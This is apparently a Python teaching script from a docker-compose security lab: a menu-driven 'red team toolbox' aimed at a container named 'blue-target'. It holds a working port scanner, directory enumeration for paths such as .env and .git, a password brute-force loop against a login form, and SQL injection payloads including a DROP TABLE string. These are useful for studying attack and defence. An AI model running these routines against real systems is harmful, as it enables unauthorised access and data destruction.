"""
red-attacker 攻擊機容器 — 純 Python 標準函式庫撰寫的選單式攻擊工具箱
不依賴 requests / nmap 等第三方套件，刻意只用 socket / urllib，方便逐行解釋原理。
"""
import socket
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

TARGET_HOST = "blue-target"  # docker-compose 服務名稱，容器內可用 DNS 解析
TARGET_PORT = 8000
BASE_URL = f"http://{TARGET_HOST}:{TARGET_PORT}"

COMMON_PORTS = [21, 22, 23, 25, 80, 443, 3306, 8000, 8080]
DIR_WORDLIST = ["admin", "backup", ".env", "login", "config", "wp-admin", ".git", "api", "test", "uploads"]
PASSWORD_LIST = ["123456", "password", "admin123", "root", "qwerty", "P@ssw0rd123"]
SQLI_PAYLOADS = ["' OR '1'='1", "admin'--", "' UNION SELECT NULL--", "1; DROP TABLE users;--"]


def port_scan():
    print(f"\n[*] 基礎埠掃描（模擬 Nmap）→ {TARGET_HOST}")
    for port in COMMON_PORTS:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.5)
        result = s.connect_ex((TARGET_HOST, port))
        status = "OPEN" if result == 0 else "closed"
        print(f"    port {port:<5} -> {status}")
        s.close()


def dir_scan():
    print(f"\n[*] 網頁目錄偵查（模擬 Dirb / Gobuster）")
    for word in DIR_WORDLIST:
        url = f"{BASE_URL}/{word}"
        try:
            req = urllib.request.Request(url, method="GET")
            with urllib.request.urlopen(req, timeout=2) as resp:
                print(f"    {url} -> {resp.status}")
        except urllib.error.HTTPError as e:
            print(f"    {url} -> {e.code}")
        except Exception as e:
            print(f"    {url} -> ERROR ({e})")


def brute_force():
    print(f"\n[*] 登入暴力破解（Brute Force）→ /login")
    for i, pwd in enumerate(PASSWORD_LIST, 1):
        data = urllib.parse.urlencode({"username": "admin", "password": pwd}).encode()
        req = urllib.request.Request(f"{BASE_URL}/login", data=data, method="POST")
        try:
            with urllib.request.urlopen(req, timeout=2) as resp:
                print(f"    嘗試 #{i} 密碼={pwd:<14} -> HTTP {resp.status}")
        except urllib.error.HTTPError as e:
            print(f"    嘗試 #{i} 密碼={pwd:<14} -> HTTP {e.code}")
        except Exception as e:
            print(f"    嘗試 #{i} 密碼={pwd:<14} -> 連線失敗，疑似已被 Fail2ban 封鎖：{e}")
            break
        time.sleep(0.3)


def sqli_probe():
    print(f"\n[*] SQL 注入特徵探測（SQLi Probe）→ /search")
    for payload in SQLI_PAYLOADS:
        q = urllib.parse.urlencode({"q": payload})
        url = f"{BASE_URL}/search?{q}"
        try:
            with urllib.request.urlopen(url, timeout=2) as resp:
                print(f"    payload={payload!r:<28} -> HTTP {resp.status}")
        except urllib.error.HTTPError as e:
            print(f"    payload={payload!r:<28} -> HTTP {e.code}")
        except Exception as e:
            print(f"    payload={payload!r:<28} -> ERROR ({e})")


def auto_all():
    port_scan()
    dir_scan()
    brute_force()
    sqli_probe()


MENU = """
================= 紅隊攻擊工具箱 (mini-sec-loop) =================
1. 基礎埠掃描       (Port Scan)
2. 網頁目錄偵查     (Dir Scan)
3. 登入暴力破解     (Brute Force)
4. SQL 注入特徵探測 (SQLi Probe)
5. 一鍵全自動攻防演示
0. 離開
===================================================================
"""


def main():
    while True:
        print(MENU)
        choice = input("請選擇動作: ").strip()
        if choice == "1":
            port_scan()
        elif choice == "2":
            dir_scan()
        elif choice == "3":
            brute_force()
        elif choice == "4":
            sqli_probe()
        elif choice == "5":
            auto_all()
        elif choice == "0":
            sys.exit(0)
        else:
            print("無效選項，請重新輸入")


if __name__ == "__main__":
    main()
